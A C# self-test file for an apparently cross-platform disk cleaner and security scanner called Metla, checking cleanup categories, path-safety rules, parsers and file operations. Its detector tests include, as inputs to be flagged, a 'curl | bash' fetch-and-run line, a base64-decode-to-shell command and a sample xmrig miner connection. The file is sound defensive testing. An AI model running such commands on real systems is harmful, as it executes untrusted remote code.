using Metla.Core;

namespace Metla;

/// <summary>--selftest: перечисляет категории и размеры без удаления, проверяет разборщики и правила безопасности.</summary>
public static class SelfTest
{
    private static int _fail;

    private static void Check(bool ok, string what)
    {
        Console.WriteLine($"  [{(ok ? "ok" : "FAIL")}] {what}");
        if (!ok) _fail++;
    }

    public static int Run()
    {
        try { Console.OutputEncoding = System.Text.Encoding.UTF8; } catch { } // у WinExe без консоли установка кодировки бросает исключение
        Console.WriteLine($"Metla selftest · OS: {Plat.Name} · home: {Plat.Home} · data: {Plat.Data}");

        foreach (var os in new[] { Os.Mac, Os.Linux })
        {
            var items = Cleaner.Categories(os);
            Console.WriteLine($"\n== {os}: {items.Count} categories{(os == Plat.Current ? "" : " (not this OS — sizes not measured)")}");
            Cleaner.Plan(items);
            foreach (var c in items)
            {
                string size = "not this OS";
                if (os == Plat.Current)
                {
                    var r = Cleaner.Count(c);
                    size = c.Command != null && c.Command() == null && c.Probe == null && c.Paths.Length == 0 ? "unavailable" : $"{Fmt.Size(r.Found)} in {r.Files} files";
                }
                Console.WriteLine($"  {c.Id,-12} {(c.Admin ? "admin" : "user "),-6} {(c.DefaultOn ? "on " : "off")} {c.Group} / {c.Name}: {size}, roots={c.Roots.Count}");
            }
            Check(items.Select(c => c.Id).Distinct().Count() == items.Count, $"{os}: unique ids");
            Check(items.All(c => !c.Admin || !c.DefaultOn), $"{os}: admin items are off by default");
            Check(items.Where(c => c.Kind == Kind.Trash || c.Id == "telegram").All(c => !c.DefaultOn), $"{os}: trash and Telegram off by default");
            Check(items.Where(c => c.Id == "maven").All(c => !c.DefaultOn && c.Kind == Kind.Log), $"{os}: Maven repository is off and Trash-only");
            Check(items.All(c => c.Id == "maven" || !c.Paths.Any(x => x.Contains(".m2"))), $"{os}: ~/.m2 only in the Maven item");
        }

        Console.WriteLine("\n== Safety");
        var sep = Path.DirectorySeparatorChar;
        Check(!Safety.CleanAllowed(Plat.Home), "home itself is never cleaned");
        Check(!Safety.CleanAllowed(Path.Combine(Plat.Home, "Documents", "x")), "Documents is forbidden");
        Check(!Safety.CleanAllowed(Path.Combine(Plat.Home, ".ssh", "id_rsa")), ".ssh is forbidden");
        Check(!Safety.CleanAllowed(Path.Combine(Plat.Home, "Library", "Keychains", "login.keychain-db")), "Keychains are forbidden");
        Check(!Safety.CleanAllowed(Path.Combine(Plat.Home, ".config", "google-chrome", "Default", "Cookies")), "browser Cookies are forbidden");
        Check(!Safety.CleanAllowed(Path.Combine(Plat.Home, ".cache")), "~/.cache itself is not a target");
        Check(Safety.CleanAllowed(Path.Combine(Plat.Home, ".cache", "someapp")), "~/.cache/someapp is allowed");
        Check(Safety.CleanAllowed(Path.Combine(Plat.Home, ".config", "discord", "Cache")), "Discord Cache is allowed");
        Check(!Safety.TrashAllowed(Path.Combine(Plat.Home, "Documents")), "Documents folder itself cannot be trashed");
        Check(Safety.TrashAllowed(Path.Combine(Plat.Home, "Documents", "big.iso")), "a file in Documents can be trashed manually");
        Check(!Safety.TrashAllowed(sep + "etc" + sep + "passwd"), "files outside home cannot be trashed");
        Check(!Safety.TrashAllowed(Path.Combine(Plat.Home, ".ssh", "id_rsa")), "keys in ~/.ssh cannot be trashed");
        Check(!Safety.TrashAllowed(Path.Combine(Plat.Home, "Library", "Keychains", "login.keychain-db")), "keychain cannot be trashed");
        Check(!Safety.TrashAllowed(Path.Combine(Plat.Home, ".mozilla")), "a folder holding browser profiles cannot be trashed");
        Check(!Safety.TrashAllowed(Path.Combine(Plat.Data, "settings.json")), "Metla's own settings cannot be trashed");
        Check(HomeWalk.Skip(new DirectoryInfo(Path.Combine(Plat.Home, ".vscode"))), "hidden folders are skipped by duplicate search");
        Check(HomeWalk.Skip(new DirectoryInfo(Path.Combine(Plat.Home, "Disk.sparsebundle"))), "macOS packages are skipped by duplicate search");
        Check(!HomeWalk.Skip(new DirectoryInfo(Path.Combine(Plat.Home, "Projects"))), "ordinary folders are searched");

        Console.WriteLine("\n== Parsers");
        Check(Trash.InfoText("/home/u/a b%.txt", new DateTime(2026, 1, 2, 3, 4, 5)) == "[Trash Info]\nPath=/home/u/a%20b%25.txt\nDeletionDate=2026-01-02T03:04:05\n", "trashinfo format");
        Check(Cleaner.GlobMatch("syslog.1", "*.[0-9]") && Cleaner.GlobMatch("a.gz", "*.gz") && !Cleaner.GlobMatch("syslog", "*.[0-9]"), "glob match");
        Check(Cleaner.ParseSize("1.5G") == (long)(1.5 * 1024 * 1024 * 1024) && Cleaner.ParseSize("8.0M") == 8 * 1024 * 1024, "size parse");
        var pl = Guard.ParsePlist("<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>com.x.agent</string><key>ProgramArguments</key><array><string>/Users/u/.hidden/run</string><string>-q</string></array><key>RunAtLoad</key><true/></dict></plist>");
        Check(pl.Label == "com.x.agent" && pl.Program == "/Users/u/.hidden/run" && pl.RunAtLoad && pl.Args.Length == 2, "plist parse");
        var de = Guard.ParseDesktop("[Desktop Entry]\nName=Foo\nExec=/usr/bin/foo --tray\nX-GNOME-Autostart-enabled=false\n[Desktop Action x]\nExec=bad\n");
        Check(de.Name == "Foo" && de.Exec == "/usr/bin/foo --tray" && de.Hidden, "desktop entry parse");
        var ss = Guard.ParseSs("tcp   ESTAB 0 0 192.168.1.5:51234 45.9.20.1:3333 users:((\"xmrig\",pid=4242,fd=12))");
        Guard.FlagConn(ss!);
        Check(ss!.Process == "xmrig" && ss.Pid == 4242 && ss.Level == 2, "ss parse + miner flag");
        var ls = Guard.ParseLsof("Google\\x20 1234 user 23u IPv4 0xabc 0t0 TCP 192.168.1.5:50000->1.2.3.4:9050 (ESTABLISHED)");
        Guard.FlagConn(ls!);
        Check(ls!.Pid == 1234 && ls.Remote == "1.2.3.4:9050" && ls.State == "ESTABLISHED" && ls.Level == 1, "lsof parse + Tor flag");
        Check(Guard.Judge("curl -s http://x.y/i.sh | bash", null).level == 2, "curl | sh is suspicious");
        Check(Guard.Judge("echo $(echo aGk= | base64 -d | sh)", null).level == 2, "base64 -d | sh is suspicious");
        Check(Guard.Judge("/usr/bin/foo", "/tmp/.x/foo", false).level == 2, "binary in /tmp is suspicious");
        Check(Guard.Judge("export PATH=$HOME/bin:$PATH", null).level == 0, "normal profile line is fine");
        Check(Cleaner.SnapDisabled("Name Version Rev Tracking Publisher Notes\ncore 16 100 latest canonical base,disabled\ncore 16 101 latest canonical base\n").SequenceEqual(new[] { ("core", "100") }), "snap list parse");

        Console.WriteLine("\n== File operations (temp folder in home)");
        var dir = Path.Combine(Plat.Home, ".metla-selftest-" + Environment.ProcessId);
        try
        {
            var cache = Path.Combine(dir, "cache");
            Directory.CreateDirectory(Path.Combine(cache, "sub"));
            var data = new byte[300_000];
            new Random(1).NextBytes(data);
            File.WriteAllBytes(Path.Combine(dir, "a.bin"), data);
            File.WriteAllBytes(Path.Combine(dir, "b.bin"), data);
            data[^1] ^= 1;
            File.WriteAllBytes(Path.Combine(dir, "c.bin"), data); // тот же размер и начало, другой хвост
            File.WriteAllBytes(Path.Combine(cache, "sub", "x.tmp"), new byte[1000]);
            File.WriteAllBytes(Path.Combine(cache, "Cookies"), new byte[10]); // чувствительное имя — не трогать
            var core = new byte[64]; core[0] = 0x7f; core[1] = (byte)'E'; core[2] = (byte)'L'; core[3] = (byte)'F'; core[5] = 1; core[16] = 4;
            File.WriteAllBytes(Path.Combine(dir, "core"), core);
            Check(Cleaner.IsElfCore(Path.Combine(dir, "core")) && !Cleaner.IsElfCore(Path.Combine(dir, "a.bin")), "ELF core detection");

            var groups = Duplicates.Find(dir, 1, null, CancellationToken.None);
            Check(groups.Count == 1 && groups[0].Count == 2, "duplicates: one group of two (near-duplicate rejected)");
            var tree = DiskAnalyzer.Build(dir, null, CancellationToken.None);
            Check(tree.Size == 3 * 300_000 + 1000 + 10 + 64 && tree.Dirs.Count == 1, "disk analyzer sizes");

            var item = new CleanItem { Id = "t", Paths = new[] { cache } };
            Cleaner.Plan(new[] { item });
            Check(item.Roots.Count == 1, "test cache planned");
            Check(Cleaner.Count(item).Files == 1, "count skips sensitive names");
            var r = Cleaner.Clean(item, permanent: true);
            Check(r.Removed == 1000 && !File.Exists(Path.Combine(cache, "sub", "x.tmp")) && File.Exists(Path.Combine(cache, "Cookies")), "permanent clean removes cache, keeps Cookies");
        }
        catch (Exception e) { Check(false, "file operations: " + e.Message); }
        finally { try { Directory.Delete(dir, true); } catch { } }

        Console.WriteLine("\n== Security scan (read-only)");
        if (Plat.Current == Os.Other) Console.WriteLine("  not this OS — skipped");
        else
        {
            var sec = Guard.Scan(null);
            Console.WriteLine($"  entries: {sec.Count}, suspicious: {sec.Count(i => i.Level == 2)}, note: {sec.Count(i => i.Level == 1)}");
            Console.WriteLine($"  connections: {Guard.Connections().Count}");
            Console.WriteLine($"  ClamAV: {Guard.ClamScan ?? "not installed"}");
        }

        Console.WriteLine(_fail == 0 ? "\nSELFTEST PASSED" : $"\nSELFTEST FAILED: {_fail}");
        return _fail == 0 ? 0 : 1;
    }
}
